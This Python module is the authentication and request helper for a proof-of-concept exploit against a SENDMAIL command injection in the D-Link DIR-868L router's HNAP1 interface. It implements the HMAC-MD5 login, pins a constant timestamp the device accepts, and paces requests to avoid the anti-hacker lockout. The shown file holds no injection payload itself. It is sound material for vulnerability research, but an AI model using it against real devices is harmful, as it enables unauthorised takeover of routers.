"""Minimal HNAP1 client for the SENDMAIL command-injection PoC.

Target: D-Link DIR-868L hardware revision B1, firmware 2.05WWB02.

Provides only what the public PoC needs: two-step HMAC-MD5 login, SOAP
body construction with automatic XML escaping, per-request HNAP_AUTH,
and a paced action request helper. No credentials, cookies, or paths are
hardcoded; configure HNAP_HOST / HNAP_PWD / HNAP_PORT via environment.
"""

import hashlib
import hmac
import os
import time
from xml.sax.saxutils import escape

import requests

HOST = os.environ.get("HNAP_HOST", "")
HTTP_PORT = os.environ.get("HNAP_PORT", "80")
PASSWORD = os.environ.get("HNAP_PWD", "")
URL = f"http://{HOST}:{HTTP_PORT}/HNAP1/" if HOST else ""
NAMESPACE = "http://purenetworks.com/HNAP1"

REQUEST_GAP = 2  # seconds between requests; avoids login_antihacker
TIMEOUT = 10

# All requests use the same accepted timestamp: the server enforces only a
# per-session monotonic high-water mark, so a constant value is accepted.
PINNED_TIMESTAMP = "1000000000"

USERNAME = "Admin"


class HnapError(Exception):
    """The test could not reach a valid vulnerability conclusion."""


def hmac_md5(key, message):
    return hmac.new(
        key.encode("latin-1"), message.encode("latin-1"), hashlib.md5
    ).hexdigest().upper()


def xml_value(text, tag):
    opening, closing = f"<{tag}>", f"</{tag}>"
    start = text.find(opening)
    end = text.find(closing, start + len(opening)) if start >= 0 else -1
    if start < 0 or end < 0:
        raise HnapError(f"Missing XML element: {tag}")
    return text[start + len(opening):end]


def soap_body(action, params=None):
    # PoC parameters are fixed literals, not untrusted XML input.
    # escape() turns '>' into '&gt;' inside the XML body; the device stores
    # the decoded value.
    inner = "".join(
        f"<{key}>{escape(str(value))}</{key}>"
        for key, value in (params or {}).items()
    )
    return (
        '<?xml version="1.0"?>'
        '<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">'
        f'<soap:Body><{action} xmlns="{NAMESPACE}/">'
        f"{inner}</{action}></soap:Body></soap:Envelope>"
    ).encode("utf-8")


def login():
    """Two-step HMAC-MD5 HNAP1 login; returns (private_key, uid)."""
    if not HOST:
        raise HnapError("HNAP_HOST is not set")
    soap_action = f'"{NAMESPACE}/Login"'
    headers = {
        "Content-Type": "text/xml; charset=utf-8",
        "SOAPAction": soap_action,
    }
    body = soap_body("Login", {
        "Action": "request",
        "Username": USERNAME,
        "LoginPassword": "",
        "Captcha": "",
    })
    try:
        response = requests.post(URL, headers=headers, data=body, timeout=TIMEOUT)
        challenge = xml_value(response.text, "Challenge")
        uid = xml_value(response.text, "Cookie")
        public_key = xml_value(response.text, "PublicKey")
    except (requests.RequestException, HnapError) as error:
        raise HnapError(f"HNAP challenge request failed: {error}") from error

    private_key = hmac_md5(public_key + PASSWORD, challenge)
    login_password = hmac_md5(private_key, challenge)
    headers["HNAP_AUTH"] = (
        f"{hmac_md5(private_key, PINNED_TIMESTAMP + soap_action)} "
        f"{PINNED_TIMESTAMP}"
    )
    headers["Cookie"] = f"uid={uid}"
    body = soap_body("Login", {
        "Action": "login",
        "Username": USERNAME,
        "LoginPassword": login_password,
        "Captcha": "",
    })
    time.sleep(REQUEST_GAP)
    try:
        response = requests.post(URL, headers=headers, data=body, timeout=TIMEOUT)
    except requests.RequestException as error:
        raise HnapError(f"HNAP login request failed: {error}") from error
    if response.status_code != 200 or "success" not in response.text.lower():
        raise HnapError(
            f"HNAP login failed: HTTP {response.status_code}; "
            "check credentials, device readiness, and login_antihacker state"
        )
    return private_key, uid


def send_action(private_key, uid, action, params=None):
    """Send one authenticated action request; returns (response, result)."""
    soap_action = f'"{NAMESPACE}/{action}"'
    headers = {
        "Content-Type": "text/xml; charset=utf-8",
        "SOAPAction": soap_action,
        "HNAP_AUTH": (
            f"{hmac_md5(private_key, PINNED_TIMESTAMP + soap_action)} "
            f"{PINNED_TIMESTAMP}"
        ),
        "Cookie": f"uid={uid}",
    }
    time.sleep(REQUEST_GAP)
    try:
        response = requests.post(
            URL, headers=headers, data=soap_body(action, params), timeout=TIMEOUT
        )
    except requests.RequestException as error:
        raise HnapError(f"{action} request failed: {error}") from error
    try:
        result = xml_value(response.text, f"{action}Result")
    except HnapError:
        result = "(none)"
    return response, result
